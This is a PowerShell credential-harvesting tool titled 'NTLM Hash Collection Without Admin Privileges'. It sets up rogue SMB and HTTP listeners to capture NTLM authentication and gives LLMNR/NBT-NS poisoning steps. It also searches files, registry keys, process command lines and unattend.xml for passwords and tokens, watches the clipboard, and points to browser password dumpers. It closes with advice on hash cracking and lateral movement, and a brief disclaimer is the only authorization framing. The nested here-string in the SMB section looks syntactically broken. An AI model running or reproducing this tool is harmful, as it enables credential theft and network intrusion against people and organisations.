# NTLM Hash Collection Without Admin Privileges
# Filename: Get-NTLM-LowPriv.ps1
# Command to use: .\Get-NTLM-LowPriv.ps1

[CmdletBinding()]
param(
    [Parameter(Mandatory=$false)]
    [string]$OutputPath = ".\NTLM_Capture_$(Get-Date -Format 'yyyyMMdd_HHmmss')",
    
    [Parameter(Mandatory=$false)]
    [ValidateSet("Network", "Memory", "Files", "Registry", "All")]
    [string]$Method = "All",
    
    [Parameter(Mandatory=$false)]
    [string]$ListenerIP = "0.0.0.0",
    
    [Parameter(Mandatory=$false)]
    [int]$Port = 445,
    
    [Parameter(Mandatory=$false)]
    [switch]$StealthMode
)

#region Initialization
Write-Host "=== NTLM Hash Collection (Non-Admin) ===" -ForegroundColor Cyan
Write-Host "Running as user: $env:USERNAME" -ForegroundColor Yellow
Write-Host "Computer: $env:COMPUTERNAME" -ForegroundColor Yellow

# Check for admin (just for info)
$isAdmin = ([Security.Principal.WindowsPrincipal] [Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole] "Administrator")
if ($isAdmin) {
    Write-Host "Admin privileges: Yes" -ForegroundColor Red
} else {
    Write-Host "Admin privileges: No" -ForegroundColor Green
}

# Create output directory
$OutputDir = New-Item -ItemType Directory -Path $OutputPath -Force
Write-Host "[+] Output directory: $OutputDir" -ForegroundColor Green
#endregion

#region Functions
function Invoke-NetworkCapture {
    <#
    .SYNOPSIS
    Sets up network listeners to capture NTLM authentication
    Uses various SMB/HTTP listener techniques
    #>
    
    Write-Host "`n[*] Setting up NTLM network capture..." -ForegroundColor Yellow
    
    $captureResults = @()
    
    # Method 1: Create rogue SMB server
    Write-Host "[*] Method 1: SMB listener setup" -ForegroundColor Green
    $smbScript = @"
# Simple SMB listener using .NET
Add-Type -TypeDefinition @"
using System;
using System.Net;
using System.Net.Sockets;
using System.Text;

public class SimpleSMBListener {
    public static void StartListener(string ip, int port) {
        try {
            TcpListener listener = new TcpListener(IPAddress.Parse(ip), port);
            listener.Start();
            Console.WriteLine("[+] SMB listener started on {0}:{1}", ip, port);
            
            while (true) {
                TcpClient client = listener.AcceptTcpClient();
                NetworkStream stream = client.GetStream();
                
                byte[] buffer = new byte[4096];
                int bytesRead = stream.Read(buffer, 0, buffer.Length);
                
                if (bytesRead > 0) {
                    string data = Encoding.ASCII.GetString(buffer, 0, bytesRead);
                    if (data.Contains("NTLMSSP")) {
                        Console.WriteLine("[+] NTLM authentication attempt detected!");
                        // Parse NTLM messages here
                    }
                }
                
                client.Close();
            }
        }
        catch (Exception ex) {
            Console.WriteLine("[!] Error: {0}", ex.Message);
        }
    }
}
"@

    # Save the SMB listener script
    $smbScriptPath = Join-Path $OutputDir "SMB_Listener.ps1"
    $smbScript | Out-File -FilePath $smbScriptPath
    Write-Host "[+] SMB listener script saved: $smbScriptPath" -ForegroundColor Green
    
    # Method 2: HTTP NTLM capture via Responder-like approach
    Write-Host "`n[*] Method 2: HTTP NTLM capture" -ForegroundColor Green
    $httpScript = @'
# HTTP server that captures NTLM authentication
$listener = New-Object System.Net.HttpListener
$listener.Prefixes.Add("http://+:8080/")
$listener.Start()

Write-Host "[+] HTTP listener started on port 8080"

while ($true) {
    $context = $listener.GetContext()
    $request = $context.Request
    $response = $context.Response
    
    # Check for NTLM auth headers
    if ($request.Headers["Authorization"] -like "*NTLM*") {
        $authHeader = $request.Headers["Authorization"]
        Write-Host "[+] NTLM Authorization Header: $authHeader"
        
        # Save to file
        Add-Content -Path "captured_ntlm.txt" -Value $authHeader
    }
    
    # Send response requiring NTLM auth
    $response.Headers.Add("WWW-Authenticate", "NTLM")
    $response.StatusCode = 401
    $response.Close()
}
'@
    
    $httpScriptPath = Join-Path $OutputDir "HTTP_NTLM_Capture.ps1"
    $httpScript | Out-File -FilePath $httpScriptPath
    Write-Host "[+] HTTP capture script saved: $httpScriptPath" -ForegroundColor Green
    
    # Method 3: LLMNR/NBT-NS Poisoning setup
    Write-Host "`n[*] Method 3: LLMNR/NBT-NS poisoning instructions" -ForegroundColor Green
    $llmnrInstructions = @"
LLMNR/NBT-NS Poisoning Setup:
1. Download Responder (https://github.com/lgandx/Responder)
2. Run: Responder -I eth0 -w -r -d
3. Or use Inveigh: .\Inveigh.ps1

Common triggers:
- \\NONEXISTENT\share (will trigger LLMNR)
- file://NONEXISTENT/share
- \\$($env:COMPUTERNAME)\fake (for NTLM relay)
"@
    
    $llmnrPath = Join-Path $OutputDir "LLMNR_Instructions.txt"
    $llmnrInstructions | Out-File -FilePath $llmnrPath
    Write-Host "[+] LLMNR/NBT-NS instructions saved: $llmnrPath" -ForegroundColor Green
    
    return @{
        SMB_Script = $smbScriptPath
        HTTP_Script = $httpScriptPath
        Instructions = $llmnrPath
    }
}

function Search-MemoryCredentials {
    <#
    .SYNOPSIS
    Searches process memory for credentials without admin rights
    #>
    
    Write-Host "`n[*] Searching process memory for credentials..." -ForegroundColor Yellow
    
    $results = @()
    
    # Method 1: Check for cleartext passwords in command lines
    Write-Host "[*] Checking process command lines..." -ForegroundColor Green
    try {
        $processes = Get-WmiObject Win32_Process | Select-Object ProcessId, Name, CommandLine
        foreach ($proc in $processes) {
            if ($proc.CommandLine -match "(password|pwd|pass|secret|key|token)=[^\s""']+") {
                Write-Host "[+] Found in $($proc.Name) (PID: $($proc.ProcessId))" -ForegroundColor Green
                $results += [PSCustomObject]@{
                    Type = "Process_CommandLine"
                    Process = $proc.Name
                    PID = $proc.ProcessId
                    Match = $matches[0]
                }
            }
        }
    } catch {
        Write-Debug "Cannot access process command lines"
    }
    
    # Method 2: Check browser memory for credentials (conceptual)
    Write-Host "[*] Checking browser processes..." -ForegroundColor Green
    $browsers = @("chrome", "firefox", "msedge", "iexplore")
    foreach ($browser in $browsers) {
        $browserProcs = Get-Process -Name $browser -ErrorAction SilentlyContinue
        if ($browserProcs) {
            Write-Host "[+] $browser is running - consider using browser memory dumping tools" -ForegroundColor Yellow
        }
    }
    
    # Method 3: Check for DPAPI accessible credentials
    Write-Host "[*] Checking for accessible DPAPI credentials..." -ForegroundColor Green
    try {
        # Windows Credential Manager (user scope)
        $credManager = "$env:USERPROFILE\AppData\Local\Microsoft\Credentials\*"
        if (Test-Path $credManager) {
            Write-Host "[+] Credential Manager files found" -ForegroundColor Green
            $results += [PSCustomObject]@{
                Type = "DPAPI_Credentials"
                Path = $credManager
                Note = "Use Mimikatz or DPAPIck to decrypt"
            }
        }
    } catch {
        Write-Debug "Cannot access credential files"
    }
    
    return $results
}

function Search-FileCredentials {
    <#
    .SYNOPSIS
    Searches files for credentials and NTLM hashes
    #>
    
    Write-Host "`n[*] Searching files for credentials..." -ForegroundColor Yellow
    
    $results = @()
    
    # Define regex patterns for credential searching
    $patterns = @(
        "[0-9a-f]{32}",                    # NTLM hash pattern
        '\$.*\$.*\$.*',                    # Crypt style hash
        "(password|pwd|pass)=[^\s""']+",    # Password in text
        '["'']?[A-Fa-f0-9]{64}["'']?',     # SHA256
        '["'']?[A-Fa-f0-9]{128}["'']?',    # SHA512/NTLMv2
        "username.*=.*",
        "token.*=.*",
        "apikey.*=.*",
        "secret.*=.*",
        "connectionstring.*=.*"
    )
    
    # Search in user directories
    $searchPaths = @(
        "$env:USERPROFILE\Desktop",
        "$env:USERPROFILE\Documents",
        "$env:USERPROFILE\Downloads",
        "$env:USERPROFILE\AppData",
        "$env:TEMP",
        "C:\Windows\Temp"
    )
    
    $fileTypes = @("*.txt", "*.xml", "*.config", "*.ini", "*.bat", "*.ps1", "*.vbs", "*.js", "*.json", "*.yaml", "*.yml")
    
    foreach ($path in $searchPaths) {
        if (Test-Path $path) {
            Write-Host "[*] Searching in: $path" -ForegroundColor Gray
            foreach ($pattern in $patterns) {
                try {
                    Get-ChildItem -Path $path -Include $fileTypes -Recurse -ErrorAction SilentlyContinue | 
                    Select-String -Pattern $pattern | 
                    ForEach-Object {
                        $results += [PSCustomObject]@{
                            File = $_.Path
                            Line = $_.LineNumber
                            Match = $_.Matches.Value
                            Pattern = $pattern
                        }
                    }
                } catch {
                    Write-Debug "Cannot search in $path"
                }
            }
        }
    }
    
    # Special: Check for unattend.xml
    $unattendPaths = @(
        "C:\Windows\Panther\unattend.xml",
        "C:\Windows\System32\sysprep\unattend.xml",
        "$env:WINDIR\Panther\unattend.xml"
    )
    
    foreach ($upath in $unattendPaths) {
        if (Test-Path $upath) {
            Write-Host "[+] Found unattend.xml: $upath" -ForegroundColor Green
            $content = Get-Content $upath -Raw -ErrorAction SilentlyContinue
            if ($content -match "Password") {
                $results += [PSCustomObject]@{
                    File = $upath
                    Line = "N/A"
                    Match = "Contains password field"
                    Pattern = "Unattend.xml"
                }
            }
        }
    }
    
    return $results
}

function Check-RegistryCredentials {
    <#
    .SYNOPSIS
    Checks registry for stored credentials (accessible without admin)
    #>
    
    Write-Host "`n[*] Checking registry for credentials..." -ForegroundColor Yellow
    
    $results = @()
    
    # User-scope registry locations
    $registryPaths = @(
        "HKCU:\Software\Microsoft\Windows\CurrentVersion\Internet Settings",
        "HKCU:\Software\Microsoft\Windows NT\CurrentVersion\Winlogon",
        "HKCU:\Software\Microsoft\Terminal Server Client\Servers",
        "HKCU:\Software\SimonTatham\PuTTY\Sessions",
        "HKCU:\Software\VanDyke\SecureCRT\Sessions",
        "HKCU:\Software\OpenSSH",
        "HKCU:\Software\Microsoft\Office\*\Common\Identity",
        "HKCU:\Software\Microsoft\OneDrive",
        "HKCU:\Software\Microsoft\Windows\CurrentVersion\Explorer\RunMRU",
        "HKCU:\Software\Microsoft\Windows\CurrentVersion\Explorer\TypedPaths"
    )
    
    foreach ($regPath in $registryPaths) {
        if (Test-Path $regPath) {
            try {
                $regValues = Get-ItemProperty -Path $regPath -ErrorAction SilentlyContinue
                if ($regValues) {
                    $regValues.PSObject.Properties | ForEach-Object {
                        if ($_.Value -and $_.Name -match "(pass|pwd|secret|token|key|login|cred)") {
                            Write-Host "[+] Found in registry: $regPath\$($_.Name)" -ForegroundColor Green
                            $results += [PSCustomObject]@{
                                RegistryPath = $regPath
                                Key = $_.Name
                                Value = $_.Value
                            }
                        }
                    }
                }
            } catch {
                Write-Debug "Cannot access registry path: $regPath"
            }
        }
    }
    
    # Check for autologon credentials (requires admin but we try)
    $autoLogonPath = "HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"
    if (Test-Path $autoLogonPath) {
        try {
            $autoValues = Get-ItemProperty -Path $autoLogonPath -ErrorAction SilentlyContinue
            if ($autoValues.DefaultUserName -or $autoValues.DefaultPassword) {
                Write-Host "[+] Autologon credentials found!" -ForegroundColor Green
                $results += [PSCustomObject]@{
                    RegistryPath = $autoLogonPath
                    Key = "Autologon"
                    Value = "Username: $($autoValues.DefaultUserName), Password present: $($null -ne $autoValues.DefaultPassword)"
                }
            }
        } catch {
            Write-Debug "Cannot access autologon registry"
        }
    }
    
    return $results
}

function Invoke-StealthTechniques {
    <#
    .SYNOPSIS
    Stealthier techniques for credential capture
    #>
    
    Write-Host "`n[*] Using stealth techniques..." -ForegroundColor Cyan
    
    $stealthResults = @()
    
    # Technique 1: Clipboard monitoring
    Write-Host "[*] Monitoring clipboard for credentials..." -ForegroundColor Green
    $clipboardScript = @'
Add-Type -AssemblyName System.Windows.Forms

while ($true) {
    if ([System.Windows.Forms.Clipboard]::ContainsText()) {
        $text = [System.Windows.Forms.Clipboard]::GetText()
        if ($text -match "(password|pwd|pass|secret|key|token)=[^\s]+" -or 
            $text -match "[0-9a-f]{32}" -or 
            $text -match "^[A-Za-z0-9+/]{20,}={0,2}$") {
            Write-Host "[Clipboard] Potential credential found: $($text.Substring(0, [Math]::Min(20, $text.Length)))..."
            Add-Content -Path "clipboard_monitor.txt" -Value "$(Get-Date): $text"
        }
    }
    Start-Sleep -Seconds 5
}
'@
    
    $clipboardPath = Join-Path $OutputDir "Clipboard_Monitor.ps1"
    $clipboardScript | Out-File -FilePath $clipboardPath
    Write-Host "[+] Clipboard monitor script: $clipboardPath" -ForegroundColor Green
    
    # Technique 2: Browser history/extraction
    Write-Host "`n[*] Browser credential extraction methods..." -ForegroundColor Green
    $browserMethods = @"
Browser Credential Extraction:
1. Chrome: %LOCALAPPDATA%\Google\Chrome\User Data\Default\Login Data
2. Firefox: %APPDATA%\Mozilla\Firefox\Profiles\*.default\logins.json
3. Edge: %LOCALAPPDATA%\Microsoft\Edge\User Data\Default\Login Data

Tools:
- LaZagne: https://github.com/AlessandroZ/LaZagne
- BrowserPasswordDump: https://github.com/priyankchheda/chrome_password_dumper
- SharpChromium: https://github.com/djhohnstein/SharpChromium
"@
    
    $browserPath = Join-Path $OutputDir "Browser_Credentials_Instructions.txt"
    $browserMethods | Out-File -FilePath $browserPath
    Write-Host "[+] Browser extraction guide: $browserPath" -ForegroundColor Green
    
    # Technique 3: COM object abuse
    Write-Host "`n[*] COM object enumeration for credentials..." -ForegroundColor Green
    try {
        # Check for credential-related COM objects
        $comObjects = Get-ChildItem "REGISTRY::HKEY_CLASSES_ROOT\CLSID" -ErrorAction SilentlyContinue | 
            ForEach-Object {
                $props = Get-ItemProperty $_.PSPath -ErrorAction SilentlyContinue
                if ($props -and $props."(default)" -match "(credential|password|vault)") {
                    $props."(default)"
                }
            }
        
        if ($comObjects) {
            Write-Host "[+] Found credential-related COM objects" -ForegroundColor Green
            $stealthResults += [PSCustomObject]@{
                Type = "COM_Objects"
                Objects = $comObjects
            }
        }
    } catch {
        Write-Debug "Cannot enumerate COM objects"
    }
    
    return $stealthResults
}
#endregion

# Main Execution
Write-Host "`n=== Starting Non-Admin Credential Collection ===" -ForegroundColor Cyan

$allResults = @{
    Network = @()
    Memory = @()
    Files = @()
    Registry = @()
    Stealth = @()
}

# Execute based on selected method
switch ($Method) {
    "Network" {
        $allResults.Network = Invoke-NetworkCapture
    }
    "Memory" {
        $allResults.Memory = Search-MemoryCredentials
    }
    "Files" {
        $allResults.Files = Search-FileCredentials
    }
    "Registry" {
        $allResults.Registry = Check-RegistryCredentials
    }
    "All" {
        $allResults.Network = Invoke-NetworkCapture
        $allResults.Memory = Search-MemoryCredentials
        $allResults.Files = Search-FileCredentials
        $allResults.Registry = Check-RegistryCredentials
    }
}

# Add stealth techniques if requested
if ($StealthMode) {
    $allResults.Stealth = Invoke-StealthTechniques
}

# Save results
Write-Host "`n=== Saving Results ===" -ForegroundColor Cyan

foreach ($category in $allResults.Keys) {
    if ($allResults[$category] -and $allResults[$category].Count -gt 0) {
        $categoryPath = Join-Path $OutputDir "$category-Findings.txt"
        
        if ($allResults[$category] -is [array]) {
            $allResults[$category] | Format-List | Out-File -FilePath $categoryPath
        } else {
            $allResults[$category] | Out-File -FilePath $categoryPath
        }
        
        Write-Host "[+] $category findings saved: $categoryPath" -ForegroundColor Green
    }
}

# Create summary report
$summaryPath = Join-Path $OutputDir "SUMMARY_Report.html"
$generatedDate = Get-Date -Format "yyyy-MM-dd HH:mm:ss"

$htmlReport = @"
<!DOCTYPE html>
<html>
<head>
    <title>Credential Collection Report</title>
    <style>
        body { font-family: Arial, sans-serif; margin: 20px; }
        h1 { color: #333; }
        .section { margin: 20px 0; padding: 15px; border-left: 4px solid #0078D4; }
        .finding { background: #f5f5f5; padding: 10px; margin: 5px 0; }
        .critical { border-left-color: #d13438; }
        .warning { border-left-color: #ffaa44; }
        .info { border-left-color: #107c10; }
    </style>
</head>
<body>
    <h1>Non-Admin Credential Collection Report</h1>
    <p>Generated: $generatedDate</p>
    <p>User: $env:USERNAME</p>
    <p>Computer: $env:COMPUTERNAME</p>
    <p>Admin Privileges: $isAdmin</p>
    
    <h2>Summary</h2>
"@

foreach ($category in $allResults.Keys) {
    $count = if ($allResults[$category] -is [array]) { $allResults[$category].Count } else { 1 }
    if ($count -gt 0) {
        $htmlReport += "<div class='section info'><h3>$category Findings: $count</h3>"
        if ($allResults[$category] -is [array]) {
            foreach ($item in $allResults[$category]) {
                $itemString = $item | Out-String
                $htmlReport += "<div class='finding'><pre>$itemString</pre></div>"
            }
        } else {
            $htmlReport += "<div class='finding'>$($allResults[$category])</div>"
        }
        $htmlReport += "</div>"
    }
}

$htmlReport += @"
    <h2>Next Steps</h2>
    <ul>
        <li>Review captured network authentication attempts</li>
        <li>Analyze found credential patterns</li>
        <li>Use hashcat/john for password cracking if hashes found</li>
        <li>Attempt lateral movement with captured credentials</li>
    </ul>
    
    <h2>Important Notes</h2>
    <div class='section warning'>
        <p><strong>Authorization Required:</strong> Only use in authorized environments</p>
        <p><strong>Data Protection:</strong> Secure all captured data</p>
        <p><strong>Legal Compliance:</strong> Follow all applicable laws and regulations</p>
    </div>
</body>
</html>
"@

$htmlReport | Out-File -FilePath $summaryPath
Write-Host "[+] HTML summary report: $summaryPath" -ForegroundColor Green

# Final instructions
Write-Host "`n=== Collection Complete ===" -ForegroundColor Cyan
Write-Host "[+] All results saved to: $OutputDir" -ForegroundColor Green
Write-Host "`n[!] Important Next Steps:" -ForegroundColor Yellow
Write-Host "1. Review the captured data for NTLM hashes" -ForegroundColor White
Write-Host "2. Use tools like hashcat/john for offline cracking" -ForegroundColor White
Write-Host "3. Check for reusability of captured credentials" -ForegroundColor White
Write-Host "4. Document all findings for penetration test report" -ForegroundColor White